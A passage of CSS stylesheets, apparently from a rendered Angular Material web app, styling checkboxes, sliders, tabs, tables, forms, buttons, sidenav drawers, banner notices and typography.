    mat-checkbox.mat-checkbox-disabled.mat-checkbox-checked.mat-accent .mat-radio-outer-circle,
    mat-checkbox.mat-checkbox-disabled.mat-radio-checked.mat-accent .mat-checkbox-background,
    mat-checkbox.mat-checkbox-disabled.mat-radio-checked.mat-accent .mat-radio-inner-circle,
    mat-checkbox.mat-checkbox-disabled.mat-radio-checked.mat-accent .mat-radio-outer-circle,
    mat-checkbox.mat-radio-disabled.mat-checkbox-checked.mat-accent .mat-checkbox-background,
    mat-checkbox.mat-radio-disabled.mat-checkbox-checked.mat-accent .mat-radio-inner-circle,
    mat-checkbox.mat-radio-disabled.mat-checkbox-checked.mat-accent .mat-radio-outer-circle,
    mat-checkbox.mat-radio-disabled.mat-radio-checked.mat-accent .mat-checkbox-background,
    mat-checkbox.mat-radio-disabled.mat-radio-checked.mat-accent .mat-radio-inner-circle,
    mat-checkbox.mat-radio-disabled.mat-radio-checked.mat-accent .mat-radio-outer-circle,
    mat-radio-button.mat-checkbox-disabled.mat-checkbox-checked.mat-accent .mat-checkbox-background,
    mat-radio-button.mat-checkbox-disabled.mat-checkbox-checked.mat-accent .mat-radio-inner-circle,
    mat-radio-button.mat-checkbox-disabled.mat-checkbox-checked.mat-accent .mat-radio-outer-circle,
    mat-radio-button.mat-checkbox-disabled.mat-radio-checked.mat-accent .mat-checkbox-background,
    mat-radio-button.mat-checkbox-disabled.mat-radio-checked.mat-accent .mat-radio-inner-circle,
    mat-radio-button.mat-checkbox-disabled.mat-radio-checked.mat-accent .mat-radio-outer-circle,
    mat-radio-button.mat-radio-disabled.mat-checkbox-checked.mat-accent .mat-checkbox-background,
    mat-radio-button.mat-radio-disabled.mat-checkbox-checked.mat-accent .mat-radio-inner-circle,
    mat-radio-button.mat-radio-disabled.mat-checkbox-checked.mat-accent .mat-radio-outer-circle,
    mat-radio-button.mat-radio-disabled.mat-radio-checked.mat-accent .mat-checkbox-background,
    mat-radio-button.mat-radio-disabled.mat-radio-checked.mat-accent .mat-radio-inner-circle,
    mat-radio-button.mat-radio-disabled.mat-radio-checked.mat-accent .mat-radio-outer-circle {
      background-color: #e1e1e1
    }

    mat-checkbox.mat-checkbox-disabled.mat-checkbox-checked.mat-accent .mat-radio-outer-circle,
    mat-checkbox.mat-checkbox-disabled.mat-radio-checked.mat-accent .mat-radio-outer-circle,
    mat-checkbox.mat-radio-disabled.mat-checkbox-checked.mat-accent .mat-radio-outer-circle,
    mat-checkbox.mat-radio-disabled.mat-radio-checked.mat-accent .mat-radio-outer-circle,
    mat-radio-button.mat-checkbox-disabled.mat-checkbox-checked.mat-accent .mat-radio-outer-circle,
    mat-radio-button.mat-checkbox-disabled.mat-radio-checked.mat-accent .mat-radio-outer-circle,
    mat-radio-button.mat-radio-disabled.mat-checkbox-checked.mat-accent .mat-radio-outer-circle,
    mat-radio-button.mat-radio-disabled.mat-radio-checked.mat-accent .mat-radio-outer-circle {
      border-color: #e1e1e1 !important
    }

    mat-checkbox.mat-checkbox-disabled .mat-checkbox-frame,
    mat-checkbox.mat-checkbox-disabled .mat-radio-frame,
    mat-checkbox.mat-radio-disabled .mat-checkbox-frame,
    mat-checkbox.mat-radio-disabled .mat-radio-frame,
    mat-radio-button.mat-checkbox-disabled .mat-checkbox-frame,
    mat-radio-button.mat-checkbox-disabled .mat-radio-frame,
    mat-radio-button.mat-radio-disabled .mat-checkbox-frame,
    mat-radio-button.mat-radio-disabled .mat-radio-frame {
      border-color: #e1e1e1
    }

    .cdk-overlay-pane .mat-autocomplete-panel {
      top: 10px
    }

    .cdk-overlay-pane .mat-autocomplete-panel.mat-autocomplete-visible {
      border-radius: 4px
    }

    .cdk-overlay-pane .mat-option {
      color: #9b9b9b;
      font-size: 14px;
      letter-spacing: 1.8px
    }

    .cdk-overlay-pane .mat-option:focus:not(.mat-option-disabled),
    .cdk-overlay-pane .mat-option:hover:not(.mat-option-disabled) {
      background-color: #0f5cac;
      color: #fff
    }

    @media only screen and (max-width:910px) {
      .cdk-overlay-pane {
        margin: auto;
        max-width: 370px;
        padding-top: 20px;
        position: static
      }
    }

    mat-button-toggle-group.mat-button-toggle-group,
    mat-button-toggle-group.mat-button-toggle-standalone {
      box-shadow: none;
      width: 100%
    }

    mat-button-toggle-group.mat-button-toggle-vertical mat-button-toggle:not(last-child) {
      margin-bottom: 15px
    }

    mat-button-toggle,
    mat-button-toggle.mat-button-toggle-group,
    mat-button-toggle.mat-button-toggle-standalone {
      border: 1px solid #9b9b9b;
      border-radius: 4px;
      box-shadow: none;
      color: #9b9b9b;
      font-size: 14px;
      font-weight: 400;
      letter-spacing: 1.8px;
      width: 100%
    }

    mat-button-toggle.mat-button-toggle-checked {
      background-color: #0f5cac;
      border-color: #0f5cac
    }

    mat-button-toggle.mat-button-toggle-checked .mat-button-toggle-label-content {
      color: #fff
    }

    mat-button-toggle .mat-button-toggle-label,
    mat-button-toggle .mat-button-toggle-label-content {
      font-weight: 400;
      width: 100%
    }

    mat-slider {
      padding: 0;
      width: 100%
    }

    mat-slider .mat-slider-track-background {
      background-color: #e1e1e1
    }

    mat-slider.mat-accent .mat-slider-track-fill {
      background-color: #0f5cac
    }

    mat-slider.mat-accent .mat-slider-thumb,
    mat-slider.mat-accent .mat-slider-thumb-label {
      background-color: #fff;
      border-color: #0f5cac;
      border-width: 1px
    }

    mat-slider.mat-slider-horizontal .mat-slider-wrapper {
      left: 0;
      right: 0;
      top: 0
    }

    mat-input-container {
      width: 100%
    }

    mat-input-container .mat-input-infix {
      border-top: 0;
      padding-top: 0
    }

    mat-input-container .mat-input-wrapper {
      padding-bottom: 6px
    }

    mat-input-container .mat-input-underline {
      bottom: 0
    }

    mat-slide-toggle.mat-override {
      position: relative
    }

    mat-slide-toggle.mat-override .mat-slide-toggle-content {
      color: #fff;
      font-size: 9px;
      letter-spacing: 1.5px;
      position: absolute;
      right: 0;
      text-align: center;
      width: 28px
    }

    mat-slide-toggle.mat-override .mat-slide-toggle-content .fa {
      font-size: 15px;
      vertical-align: middle
    }

    mat-slide-toggle.mat-override .mat-slide-toggle-label-on {
      display: none
    }

    mat-slide-toggle.mat-override .mat-slide-toggle-bar {
      border-radius: 100px;
      height: 26px;
      margin-right: 0;
      width: 54px
    }

    mat-slide-toggle.mat-override .mat-slide-toggle-thumb-container {
      left: 2px;
      top: 1px
    }

    mat-slide-toggle.mat-override .mat-slide-toggle-thumb-container .mat-slide-toggle-thumb {
      height: 24px;
      width: 24px
    }

    mat-slide-toggle.mat-override.mat-slide-toggle.mat-checked .mat-slide-toggle-content {
      left: 0
    }

    mat-slide-toggle.mat-override.mat-slide-toggle.mat-checked .mat-slide-toggle-label-off {
      display: none
    }

    mat-slide-toggle.mat-override.mat-slide-toggle.mat-checked .mat-slide-toggle-label-on {
      display: block
    }

    mat-slide-toggle.mat-override.mat-slide-toggle.mat-checked .mat-slide-toggle-thumb-container {
      -webkit-transform: translate3d(26px, 0, 0);
      transform: translate3d(26px, 0, 0)
    }

    mat-slide-toggle.mat-override.mat-slide-toggle.mat-checked .mat-slide-toggle-thumb {
      background-color: #fff
    }

    mat-slide-toggle.mat-override.mat-slide-toggle.mat-checked .mat-slide-toggle-bar {
      background-color: #0f5cac
    }

    mat-progress-bar.mat-progress-bar-big {
      padding: 13px 0
    }

    mat-progress-bar.mat-progress-bar-round {
      border-radius: 11px;
      height: 6px
    }

    mat-progress-bar.mat-progress-bar-round .mat-progress-bar-buffer {
      background-color: #dbdbdb
    }

    mat-progress-bar.mat-progress-bar-round .mat-progress-bar-fill::after {
      border-radius: 11px
    }

    mat-progress-bar.mat-progress-bar-round.color .mat-progress-bar-fill::after {
      -webkit-animation: none;
      animation: none;
      content: '';
      display: inline-block;
      left: 0
    }

    mat-progress-bar.mat-progress-bar-round.color.color-red .mat-progress-bar-fill::after {
      background-color: #ff001f
    }

    mat-progress-bar.mat-progress-bar-round.color.color-yellow .mat-progress-bar-fill::after {
      background-color: #f8e81c
    }

    mat-progress-bar.mat-progress-bar-round.color.color-green .mat-progress-bar-fill::after {
      background-color: #b8e986
    }

    mat-progress-bar.mat-progress-bar-round.color.color-aqua .mat-progress-bar-fill::after {
      background-color: #50e3c2
    }

    mat-tab-group.mat-tab-group.mat-primary .mat-tab-header,
    mat-tab-group.mat-tab-group.mat-primary .mat-tab-nav-bar {
      border-bottom: 0
    }

    mat-tab-group.mat-tab-group.mat-primary .mat-tab-labels {
      background-color: rgba(144, 19, 254, .09)
    }

    mat-tab-group.mat-tab-group.mat-primary .mat-tab-labels .mat-tab-label {
      color: #0f5cac;
      flex-basis: 100%;
      font-size: 12px;
      font-weight: 700;
      letter-spacing: 1.5px;
      opacity: 1
    }

    mat-tab-group.mat-tab-group.mat-primary .mat-tab-labels .mat-tab-label.mat-tab-label-active,
    mat-tab-group.mat-tab-group.mat-primary .mat-tab-labels .mat-tab-label:focus {
      background-color: #0f5cac;
      color: #fff
    }

    mat-tab-group.mat-tab-group.mat-primary .mat-ink-bar {
      display: none
    }

    .mat-form-field {
      width: 100%
    }

    .mat-form-field .mat-chip-list .mat-chip-list-wrapper {
      display: flex;
      flex-wrap: nowrap;
      height: 100%
    }

    .mat-form-field .mat-chip-list .mat-chip-list-wrapper .mat-chip {
      border: 1px solid #0f5cac;
      border-radius: 4px;
      box-shadow: none;
      font-size: 14px;
      letter-spacing: 1.8px;
      margin-left: 0 !important;
      margin-right: 8px !important;
      padding: 4px 7px
    }

    .mat-form-field .mat-chip-list .mat-chip-list-wrapper .mat-chip.filled {
      background-color: #0f5cac;
      color: #fff
    }

    .mat-form-field .mat-chip-list .mat-chip-list-wrapper .mat-chip.filled .fa {
      color: #fff
    }

    .mat-form-field .mat-chip-list .mat-chip-list-wrapper .mat-chip.regular {
      background-color: transparent;
      color: #0f5cac
    }

    .mat-form-field .mat-chip-list .mat-chip-list-wrapper .mat-chip.regular .fa {
      color: #0f5cac
    }

    .mat-form-field .mat-chip-list .mat-chip-list-wrapper .mat-chip .fa {
      opacity: 1
    }

    .mat-form-field .mat-chip-list .mat-chip-list-wrapper .mat-chip-input {
      flex-basis: 100%;
      height: 100%;
      margin: 0
    }

    .mat-form-field .mat-input-underline {
      display: none
    }

    .table-wrapper .table tbody tr td,
    .table-wrapper .table thead tr td,
    .table-wrapper ng2-smart-table table tbody tr td,
    .table-wrapper ng2-smart-table table thead tr td,
    ng2-smart-table .table-wrapper table tbody tr td,
    ng2-smart-table .table-wrapper table thead tr td {
      color: #555;
      font-size: 12px;
      letter-spacing: 1.5px
    }

    .table-wrapper .table tbody tr td .profile-pic,
    .table-wrapper .table thead tr td .profile-pic,
    .table-wrapper ng2-smart-table table tbody tr td .profile-pic,
    .table-wrapper ng2-smart-table table thead tr td .profile-pic,
    ng2-smart-table .table-wrapper table tbody tr td .profile-pic,
    ng2-smart-table .table-wrapper table thead tr td .profile-pic {
      border-radius: 50%;
      height: auto;
      width: 30px
    }

    .table-wrapper {
      overflow-y: hidden
    }

    .table-wrapper .table th,
    .table-wrapper ng2-smart-table table th,
    ng2-smart-table .table-wrapper table th {
      padding: 15px
    }

    .table-wrapper .table thead tr th,
    .table-wrapper ng2-smart-table table thead tr th,
    ng2-smart-table .table-wrapper table thead tr th {
      color: #0f5cac;
      font-size: 14px;
      font-weight: 700;
      letter-spacing: 1.3px;
      text-transform: uppercase
    }

    .table-wrapper .table tbody tr,
    .table-wrapper ng2-smart-table table tbody tr,
    ng2-smart-table .table-wrapper table tbody tr {
      cursor: pointer;
      transition: background-color 1s
    }

    .table-wrapper .table tbody tr:hover,
    .table-wrapper ng2-smart-table table tbody tr:hover,
    ng2-smart-table .table-wrapper table tbody tr:hover {
      background-color: #9b9b9b !important
    }

    .table-wrapper .table.table-stripes thead tr th,
    .table-wrapper ng2-smart-table table thead tr th,
    ng2-smart-table .table-wrapper table thead tr th {
      border-bottom: 0
    }

    .table-wrapper .table.table-stripes tbody tr:nth-child(odd),
    .table-wrapper ng2-smart-table table tbody tr:nth-child(odd),
    ng2-smart-table .table-wrapper table tbody tr:nth-child(odd) {
      background-color: #f6f6f6
    }

    .table-wrapper .table.table-stripes tbody tr td,
    .table-wrapper ng2-smart-table table tbody tr td,
    ng2-smart-table .table-wrapper table tbody tr td {
      border-top: 0
    }

    .table-wrapper .table.table-lines thead tr th,
    .table-wrapper ng2-smart-table table.table-lines thead tr th,
    ng2-smart-table .table-wrapper table.table-lines thead tr th {
      border-bottom: 0
    }

    .form-stacked .form-group .form-label {
      line-height: normal;
      margin-bottom: 5px;
      text-align: left
    }

    .checkbox-inline {
      display: inline-block
    }

    .form-group {
      margin-bottom: 10px
    }

    .form-group .validation-errors {
      color: #ff001f
    }

    .form-group .help-block {
      font-size: 14px;
      letter-spacing: 1.8px
    }

    .form-group .help-block em {
      color: #0f5cac
    }

    .form-group .form-label {
      color: #9b9b9b;
      font-size: 12px;
      letter-spacing: 1.5px;
      line-height: 38px;
      text-align: right
    }

    .form-group .form-label.form-label-big {
      color: #0f5cac;
      font-size: 14px
    }

    .form-group.form-group-vertical .form-label {
      color: #9b9b9b;
      font-size: 12px;
      vertical-align: top
    }

    .form-group.form-group-vertical .form-control {
      display: block;
      width: 100%
    }

    .form-group .input-validation {
      width: 100%
    }

    .form-group .input-validation .validation-message {
      color: #9b9b9b;
      display: block;
      font-size: 14px;
      font-weight: 500;
      letter-spacing: 1.8px;
      margin-left: 12px
    }

    .form-group:last-child {
      margin-bottom: 0
    }

    .form-group .label {
      border-radius: 8px;
      font-size: 14px;
      letter-spacing: 1.8px;
      padding: 8px 12px
    }

    .form-group .label.label-danger {
      background-color: #fff3f4;
      color: #d0011b
    }

    .form-control,
    .form-control-static,
    .input-group-addon {
      background-color: transparent;
      color: #4a4a4a;
      font-size: 14px;
      height: 38px;
      letter-spacing: 1.8px
    }

    .form-control,
    .input-group-addon {
      border-radius: 4px;
      box-shadow: none;
      border: 1px solid #e1e1e1
    }

    .form-control::-webkit-input-placeholder,
    .input-group-addon::-webkit-input-placeholder {
      color: #e1e1e1
    }

    .form-control:-moz-placeholder,
    .input-group-addon:-moz-placeholder {
      color: #e1e1e1
    }

    .form-control::-moz-placeholder,
    .input-group-addon::-moz-placeholder {
      color: #e1e1e1
    }

    .form-control:-ms-input-placeholder,
    .input-group-addon:-ms-input-placeholder {
      color: #e1e1e1
    }

    .btn-form {
      background-color: #0f5cac;
      border-radius: 5px;
      color: #fff;
      font-size: 12px;
      font-weight: 700;
      letter-spacing: 1.3px;
      padding: 10px;
      transition: border-color .5s, color .5s, background-color .5s;
      border: 1px solid #0f5cac
    }

    .btn-form:hover {
      background-color: rgba(15, 92, 172, .6);
      border-color: rgba(15, 92, 172, .7);
      color: #fff
    }

    .btn-form.active,
    .btn-form.focus,
    .btn-form:active,
    .btn-form:focus {
      background-color: #0f5cac;
      border-color: #0f5cac;
      color: #fff
    }

    mat-sidenav-container.mat-sidenav-container,
    mat-sidenav.main-sidenav {
      height: calc(100vh - 60px)
    }

    mat-sidenav-container.mat-sidenav-container {
      width: 100%
    }

    mat-sidenav.main-sidenav {
      width: initial;
      min-width: initial;
      background: 0 0;
      padding: 0 15px 0 0
    }

    body {
      background-color: #f0f0f0;
      font-family: Lato, Helvetica, sans-serif
    }

    .btn-action {
      background-color: #0f5cac;
      border-radius: 5px;
      color: #fff;
      font-size: 12px;
      font-weight: 700;
      letter-spacing: 1.3px;
      padding: 10px;
      transition: border-color .5s, color .5s, background-color .5s;
      width: 100%;
      border: 1px solid #0f5cac
    }

    .btn-action:hover {
      background-color: rgba(15, 92, 172, .6);
      border-color: rgba(15, 92, 172, .7);
      color: #fff
    }

    .btn-action.active,
    .btn-action.focus,
    .btn-action:active,
    .btn-action:focus {
      background-color: #0f5cac;
      border-color: #0f5cac;
      color: #fff
    }

    .btn-action .fa {
      font-size: 20px;
      line-height: 22px;
      margin-left: 20px;
      vertical-align: bottom
    }

    .btn-action:disabled,
    btn-action[disabled] {
      background-color: #0f5cac;
      border-radius: 5px;
      color: #fff;
      font-size: 12px;
      font-weight: 700;
      letter-spacing: 1.3px;
      padding: 10px;
      transition: border-color .5s, color .5s, background-color .5s;
      width: 100%;
      cursor: not-allowed;
      opacity: .5;
      border: 1px solid #0f5cac
    }

    .btn-action:disabled:hover,
    btn-action[disabled]:hover {
      background-color: rgba(15, 92, 172, .6);
      border-color: rgba(15, 92, 172, .7);
      color: #fff
    }

    .btn-action:disabled.active,
    .btn-action:disabled.focus,
    .btn-action:disabled:active,
    .btn-action:disabled:focus,
    btn-action[disabled].active,
    btn-action[disabled].focus,
    btn-action[disabled]:active,
    btn-action[disabled]:focus {
      background-color: #0f5cac;
      border-color: #0f5cac;
      color: #fff
    }

    .btn-action:disabled .fa,
    btn-action[disabled] .fa {
      font-size: 20px;
      line-height: 22px;
      margin-left: 20px;
      vertical-align: bottom
    }

    .btn-close {
      background-color: #fff;
      border-radius: 5px;
      color: #0f5cac;
      font-size: 12px;
      font-weight: 700;
      letter-spacing: 1.3px;
      padding: 10px;
      transition: border-color .5s, color .5s, background-color .5s;
      width: 100%;
      border: 1px solid #0f5cac
    }

    .btn-close:hover {
      background-color: rgba(255, 255, 255, .6);
      border-color: rgba(15, 92, 172, .7);
      color: #0f5cac
    }

    .btn-close.active,
    .btn-close.focus,
    .btn-close:active,
    .btn-close:focus {
      background-color: #fff;
      border-color: #0f5cac;
      color: #0f5cac
    }

    .btn-close .fa {
      font-size: 20px;
      line-height: 22px;
      margin-left: 20px;
      vertical-align: bottom
    }

    .main-navbar-container {
      align-items: center;
      background-color: #ffff;
      box-shadow: 0 2px 4px 0 rgba(0, 0, 0, .32);
      display: flex;
      position: fixed
    }

    .main-content-container {
      padding-top: 60px
    }

    .main-content-container .mat-sidenav-container .mat-drawer.mat-drawer-push {
      background-color: transparent
    }

    .main-content-container .main-content-outer {
      padding-left: 15px;
      padding-right: 30px
    }

    @media only screen and (max-width:767px) {
      .form-group .form-label {
        text-align: left
      }

      .main-content-container .main-content-outer {
        padding-right: 15px
      }
    }

    .main-content-container-login {
      padding-top: 1px
    }

    .main-content-container-login .mat-sidenav-container .mat-drawer.mat-drawer-push {
      background-color: transparent
    }

    .main-content-container-login .main-content-outer {
      padding-left: 0;
      padding-right: 0
    }

    @media only screen and (max-width:767px) {
      .main-content-container-login .main-content-outer {
        padding-right: 15px
      }
    }

    .mat-sidenav-container {
      background-color: transparent
    }

    .alert-banner-container {
      width: 100%;
      height: 2px;
      position: -webkit-sticky;
      position: sticky;
      top: 15px;
      z-index: 1000
    }

    .card {
      background-color: #fff;
      border-radius: 5px;
      box-shadow: 0 2px 9px 0 rgba(0, 0, 0, .06);
      color: #0f5cac;
      margin-bottom: 20px;
      padding: 20px
    }

    .card.card-no-padding {
      padding: 0
    }

    .card .title {
      margin-bottom: 20px
    }

    .card .title .main-title {
      font-size: 28px;
      font-weight: 300;
      letter-spacing: 2.3px;
      margin: 0;
      text-align: left
    }

    .card .title .sub-title {
      color: #9b9b9b;
      display: block;
      font-size: 14px;
      letter-spacing: 1.8px;
      margin-top: 7px
    }

    .card .title .line {
      border-color: #e1e1e1;
      margin-bottom: 0;
      margin-top: 10px
    }

    .color-red {
      color: #ff001f
    }

    .color-green {
      color: #7ed321
    }

    .color-aqua {
      color: #50e3c2
    }

    .color-orange {
      color: #f5a623
    }

    .fill-remaining-space {
      flex: 1 1 auto
    }
  </style>
  <style>
    app-responsive-breakpoints {
      display: block
    }

    app-responsive-breakpoints .visible-xs-or-sm-block {
      display: none !important
    }

    @media (max-width:991px) {
      app-responsive-breakpoints .visible-xs-or-sm-block {
        display: block !important
      }
    }
  </style>
  <style>
    .mat-drawer-container {
      position: relative;
      z-index: 1;
      box-sizing: border-box;
      -webkit-overflow-scrolling: touch;
      display: block;
      overflow: hidden
    }

    .mat-drawer-container[fullscreen] {
      top: 0;
      left: 0;
      right: 0;
      bottom: 0;
      position: absolute
    }

    .mat-drawer-container[fullscreen].mat-drawer-opened {
      overflow: hidden
    }

    .mat-drawer-container.mat-drawer-container-explicit-backdrop .mat-drawer-side {
      z-index: 3
    }

    .mat-drawer-container.ng-animate-disabled .mat-drawer-backdrop,
    .mat-drawer-container.ng-animate-disabled .mat-drawer-content,
    .ng-animate-disabled .mat-drawer-container .mat-drawer-backdrop,
    .ng-animate-disabled .mat-drawer-container .mat-drawer-content {
      transition: none
    }

    .mat-drawer-backdrop {
      top: 0;
      left: 0;
      right: 0;
      bottom: 0;
      position: absolute;
      display: block;
      z-index: 3;
      visibility: hidden
    }

    .mat-drawer-backdrop.mat-drawer-shown {
      visibility: visible
    }

    .mat-drawer-transition .mat-drawer-backdrop {
      transition-duration: .4s;
      transition-timing-function: cubic-bezier(.25, .8, .25, 1);
      transition-property: background-color, visibility
    }

    @media (-ms-high-contrast:active) {
      .mat-drawer-backdrop {
        opacity: .5
      }
    }

    .mat-drawer-content {
      position: relative;
      z-index: 1;
      display: block;
      height: 100%;
      overflow: auto
    }

    .mat-drawer-transition .mat-drawer-content {
      transition-duration: .4s;
      transition-timing-function: cubic-bezier(.25, .8, .25, 1);
      transition-property: transform, margin-left, margin-right
    }

    .mat-drawer {
      position: relative;
      z-index: 4;
      display: block;
      position: absolute;
      top: 0;
      bottom: 0;
      z-index: 3;
      outline: 0;
      box-sizing: border-box;
      overflow-y: auto;
      transform: translate3d(-100%, 0, 0)
    }

    @media (-ms-high-contrast:active) {

      .mat-drawer,
      [dir=rtl] .mat-drawer.mat-drawer-end {
        border-right: solid 1px currentColor
      }
    }

    @media (-ms-high-contrast:active) {

      .mat-drawer.mat-drawer-end,
      [dir=rtl] .mat-drawer {
        border-left: solid 1px currentColor;
        border-right: none
      }
    }

    .mat-drawer.mat-drawer-side {
      z-index: 2
    }

    .mat-drawer.mat-drawer-end {
      right: 0;
      transform: translate3d(100%, 0, 0)
    }

    [dir=rtl] .mat-drawer {
      transform: translate3d(100%, 0, 0)
    }

    [dir=rtl] .mat-drawer.mat-drawer-end {
      left: 0;
      right: auto;
      transform: translate3d(-100%, 0, 0)
    }

    .mat-drawer-inner-container {
      width: 100%;
      height: 100%;
      overflow: auto;
      -webkit-overflow-scrolling: touch
    }

    .mat-sidenav-fixed {
      position: fixed
    }
  </style>
  <style>
    input[type=number][_ngcontent-ieb-c6] {
      -moz-appearance: textfield
    }

    input[type=number][_ngcontent-ieb-c6]::-webkit-inner-spin-button,
    input[type=number][_ngcontent-ieb-c6]::-webkit-outer-spin-button {
      -webkit-appearance: none;
      margin: 0
    }

    .banner-notice-container[_ngcontent-ieb-c6] {
      position: -webkit-sticky;
      position: sticky;
      top: 30px;
      display: flex;
      justify-content: center;
      padding: 16px 12px;
      margin: auto;
      z-index: 1000
    }

    .banner-notice[_ngcontent-ieb-c6] {
      background-color: #fff;
      width: 100%;
      padding: 16px;
      border-radius: 8px;
      align-self: center;
      display: flex;
      align-items: center;
      gap: 16px;
      box-shadow: rgba(67, 71, 85, .27) 0 0 .25em, rgba(90, 125, 188, .05) 0 .25em 1em
    }

    .banner-notice[_ngcontent-ieb-c6] p[_ngcontent-ieb-c6] {
      margin: 0;
      padding-right: 20px
    }

    .banner-notice[_ngcontent-ieb-c6] p[_ngcontent-ieb-c6] span[_ngcontent-ieb-c6] {
      font-weight: 700;
      letter-spacing: 2px
    }

    .banner-notice.error[_ngcontent-ieb-c6] {
      border-left: 7px solid #eb5757
    }

    .banner-notice.success[_ngcontent-ieb-c6] {
      border-left: 7px solid #38b54a
    }

    .banner-close-btn[_ngcontent-ieb-c6] {
      width: 24px;
      height: 24px;
      background: #9c9c9c;
      border: none;
      border-radius: 20px;
      cursor: pointer;
      position: absolute;
      top: 25px;
      right: 25px;
      color: #4f4f4f;
      padding-bottom: 2px
    }

    .banner-close-btn[_ngcontent-ieb-c6]:focus {
      outline: 0
    }
  </style>
  <style>
    .mat-badge-content[_ngcontent-ieb-c9] {
      font-weight: 600;
      font-size: 12px;
      font-family: Roboto, "Helvetica Neue", sans-serif
    }

    .mat-badge-small[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      font-size: 6px
    }

    .mat-badge-large[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      font-size: 24px
    }

    .mat-h1[_ngcontent-ieb-c9],
    .mat-headline[_ngcontent-ieb-c9],
    .mat-typography[_ngcontent-ieb-c9] h1[_ngcontent-ieb-c9] {
      font: 400 24px/32px Roboto, "Helvetica Neue", sans-serif;
      margin: 0 0 16px
    }

    .mat-h2[_ngcontent-ieb-c9],
    .mat-title[_ngcontent-ieb-c9],
    .mat-typography[_ngcontent-ieb-c9] h2[_ngcontent-ieb-c9] {
      font: 500 20px/32px Roboto, "Helvetica Neue", sans-serif;
      margin: 0 0 16px
    }

    .mat-h3[_ngcontent-ieb-c9],
    .mat-subheading-2[_ngcontent-ieb-c9],
    .mat-typography[_ngcontent-ieb-c9] h3[_ngcontent-ieb-c9] {
      font: 400 16px/28px Roboto, "Helvetica Neue", sans-serif;
      margin: 0 0 16px
    }

    .mat-h4[_ngcontent-ieb-c9],
    .mat-subheading-1[_ngcontent-ieb-c9],
    .mat-typography[_ngcontent-ieb-c9] h4[_ngcontent-ieb-c9] {
      font: 400 15px/24px Roboto, "Helvetica Neue", sans-serif;
      margin: 0 0 16px
    }

    .mat-h5[_ngcontent-ieb-c9],
    .mat-typography[_ngcontent-ieb-c9] h5[_ngcontent-ieb-c9] {
      font: 400 11.62px/20px Roboto, "Helvetica Neue", sans-serif;
      margin: 0 0 12px
    }

    .mat-h6[_ngcontent-ieb-c9],
    .mat-typography[_ngcontent-ieb-c9] h6[_ngcontent-ieb-c9] {
      font: 400 9.38px/20px Roboto, "Helvetica Neue", sans-serif;
      margin: 0 0 12px
    }

    .mat-body-2[_ngcontent-ieb-c9],
    .mat-body-strong[_ngcontent-ieb-c9] {
      font: 500 14px/24px Roboto, "Helvetica Neue", sans-serif
    }

    .mat-body[_ngcontent-ieb-c9],
    .mat-body-1[_ngcontent-ieb-c9],
    .mat-typography[_ngcontent-ieb-c9] {
      font: 400 14px/20px Roboto, "Helvetica Neue", sans-serif
    }

    .mat-body[_ngcontent-ieb-c9] p[_ngcontent-ieb-c9],
    .mat-body-1[_ngcontent-ieb-c9] p[_ngcontent-ieb-c9],
    .mat-typography[_ngcontent-ieb-c9] p[_ngcontent-ieb-c9] {
      margin: 0 0 12px
    }

    .mat-caption[_ngcontent-ieb-c9],
    .mat-small[_ngcontent-ieb-c9] {
      font: 400 12px/20px Roboto, "Helvetica Neue", sans-serif
    }

    .mat-display-4[_ngcontent-ieb-c9],
    .mat-typography[_ngcontent-ieb-c9] .mat-display-4[_ngcontent-ieb-c9] {
      font: 300 112px/112px Roboto, "Helvetica Neue", sans-serif;
      margin: 0 0 56px;
      letter-spacing: -.05em
    }

    .mat-display-3[_ngcontent-ieb-c9],
    .mat-typography[_ngcontent-ieb-c9] .mat-display-3[_ngcontent-ieb-c9] {
      font: 400 56px/56px Roboto, "Helvetica Neue", sans-serif;
      margin: 0 0 64px;
      letter-spacing: -.02em
    }

    .mat-display-2[_ngcontent-ieb-c9],
    .mat-typography[_ngcontent-ieb-c9] .mat-display-2[_ngcontent-ieb-c9] {
      font: 400 45px/48px Roboto, "Helvetica Neue", sans-serif;
      margin: 0 0 64px;
      letter-spacing: -.005em
    }

    .mat-display-1[_ngcontent-ieb-c9],
    .mat-typography[_ngcontent-ieb-c9] .mat-display-1[_ngcontent-ieb-c9] {
      font: 400 34px/40px Roboto, "Helvetica Neue", sans-serif;
      margin: 0 0 64px
    }

    .mat-bottom-sheet-container[_ngcontent-ieb-c9] {
      font: 400 14px/20px Roboto, "Helvetica Neue", sans-serif
    }

    .mat-button[_ngcontent-ieb-c9],
    .mat-fab[_ngcontent-ieb-c9],
    .mat-flat-button[_ngcontent-ieb-c9],
    .mat-icon-button[_ngcontent-ieb-c9],
    .mat-mini-fab[_ngcontent-ieb-c9],
    .mat-raised-button[_ngcontent-ieb-c9],
    .mat-stroked-button[_ngcontent-ieb-c9] {
      font-family: Roboto, "Helvetica Neue", sans-serif;
      font-size: 14px;
      font-weight: 500
    }

    .mat-button-toggle[_ngcontent-ieb-c9],
    .mat-card[_ngcontent-ieb-c9] {
      font-family: Roboto, "Helvetica Neue", sans-serif
    }

    .mat-card-title[_ngcontent-ieb-c9] {
      font-size: 24px;
      font-weight: 500
    }

    .mat-card-header[_ngcontent-ieb-c9] .mat-card-title[_ngcontent-ieb-c9] {
      font-size: 20px
    }

    .mat-card-content[_ngcontent-ieb-c9],
    .mat-card-subtitle[_ngcontent-ieb-c9] {
      font-size: 14px
    }

    .mat-checkbox[_ngcontent-ieb-c9] {
      font-family: Roboto, "Helvetica Neue", sans-serif
    }

    .mat-checkbox-layout[_ngcontent-ieb-c9] .mat-checkbox-label[_ngcontent-ieb-c9] {
      line-height: 24px
    }

    .mat-chip[_ngcontent-ieb-c9] {
      font-size: 14px;
      font-weight: 500
    }

    .mat-chip[_ngcontent-ieb-c9] .mat-chip-remove.mat-icon[_ngcontent-ieb-c9],
    .mat-chip[_ngcontent-ieb-c9] .mat-chip-trailing-icon.mat-icon[_ngcontent-ieb-c9] {
      font-size: 18px
    }

    .mat-table[_ngcontent-ieb-c9] {
      font-family: Roboto, "Helvetica Neue", sans-serif
    }

    .mat-header-cell[_ngcontent-ieb-c9] {
      font-size: 12px;
      font-weight: 500
    }

    .mat-cell[_ngcontent-ieb-c9],
    .mat-footer-cell[_ngcontent-ieb-c9] {
      font-size: 14px
    }

    .mat-calendar[_ngcontent-ieb-c9] {
      font-family: Roboto, "Helvetica Neue", sans-serif
    }

    .mat-calendar-body[_ngcontent-ieb-c9] {
      font-size: 13px
    }

    .mat-calendar-body-label[_ngcontent-ieb-c9],
